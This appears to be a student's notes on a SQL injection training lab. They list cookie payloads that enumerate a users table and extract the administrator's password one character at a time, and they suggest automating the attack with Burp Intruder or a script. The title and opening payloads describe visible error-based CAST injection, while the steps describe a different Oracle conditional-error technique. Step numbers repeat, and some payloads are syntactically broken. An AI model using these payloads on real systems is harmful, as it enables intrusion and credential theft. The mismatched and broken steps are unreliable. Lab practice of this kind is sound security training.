## Lab: Visible error-based SQL injection 
* Vulnerability: Visible error-based SQL injection via Tracking cookie
* Payload: TrackingId=xyz' 
	   TrackingId=xyz'--
	   TrackingId=xyz'AND CAST((SELECT 1) AS int)--
	   TrackingId=xyz'AND 1=CAST((SELECT 1) AS int)--
	   TrackingId=xyz'AND 1=CAST((SELECT username FROM users) AS int)--
	   TrackingId='AND 1=CAST((SELECT username FROM users) AS int)--
	   TrackingId='AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
	   TrackingId='AND 1=CAST((SELECT password FROM users) AS int)--

* What i did: 
-- Step 1: Verify that an error message is received by appending a single quotation mark to;
  TrackingId=xyz'  → Error message received (true)
  TrackingId=xyz'-- → Error meassge disappears (false)
  By adding comment characters(--), you "Comment" the rest of the query, including the extra single-quote char that's causing the error
-- Step 2: Adapt the query to incled a generic SELECT subquery and CAST the returned value as an INT data type
   TrackingId=xyz' AND CAST((SELECT 1) AS int)--          → The query appears to be invalid, maybe due to the database type
   TrackingId=xyz'||(SELECT '' FROM dual)||'   → Valid. 
  -This indicate the target is probably using an Oracle database, Which requeries all [SELECT] statements to explicitly specify a table name. 
  -NB: dual is a dummy table that comes with Oracle databases    
-- Step 3: Verify that the [users] table exists
   TrackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||' → No error is returned, you can infer that the table exists
  -NB: [WHERE ROWNUM = 1] condition is important here to prevent the query from returning more than one row, which would break our concatenation.

-- Step 4: Exploiting the database behaviour to test conditions
   TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'  → Contains a divide-by-zero, which causes and the condition is true which causes error message appeared 
   TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||' →Condition is false,  error message disappeared
  -This demonstrate that you can trigger an error conditionally on the truth of a specific condition. The [CASE] statement test a condition and 
   evaluates to one expression(THEN part) if the condition is true, and another expression(ELSE part) if the condition is false.

-- Steo 5: Using the behaviour to test whether specific entries exist in a table
   TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' FROM users WHERE username ='administrator')||' → Error is received which confirm that there is a user called administrator
  -NB: Remember to use WHERE ROWNUM = 1 to avoid row errors

-- Step 6: Determining The length of the password
   TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username ='administrator')||' → Error received. This condition should be true confirming
   that the password is greater than 1 character in length.
  -Send a series of follow up values to test different password lengths(i.e LENGTH(password)>18 or LENGTH(password)=20

-- Step 4: Extract each character
   TrackingId=xyz'||(SELECT CASE THEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username ='administrator)|| '
   Change position (1,2,3...) and character (a-z,0-9) until a 500 Internal Server Error appears. That character is correct.
-- Step 5: Automation:
   Manual extraction is too slow. So i use Burpe Intruder(one position at a time, Simple list a-z+0-9, grep for "Internal Server Error") or write a Python requests script to automate all 720 combinations.
-- Step 6: Binary search optimization:
   Instead of testing equality for each character, use > comparisons to narrow down the value faster. Test >'m' if true, character is in second half of alphabet. Halves the number of requests needed. This is
   particularly usefull when determining the length of the password 

- **Key concept:** Key concept: Error-based blind data extraction. When an application suppresses standard query outputs but still responds with distinct server errors (like a 500 status code) on database crashes,
   attackers can weaponize runtime exceptions to leak data. By using conditional statements, a multi-character password can be extracted piece-by-piece, treating a server crash as a "true" binary response. 
  - I extracted a 20-character password from  a database that showed me absolutely nothing, using only one bit of information per request. That the power and patience of blind SQLi.

- **Real world:** : Organizations often secure applications by turning off detailed frontend database errors, but fail to handle generic unhandled server exceptions properly. Attackers use automated tools to
   map out blind vulnerabilities, executing binary search logic over thousands of web requests to dump sensitive password tables without ever seeing a traditional SQL error message.
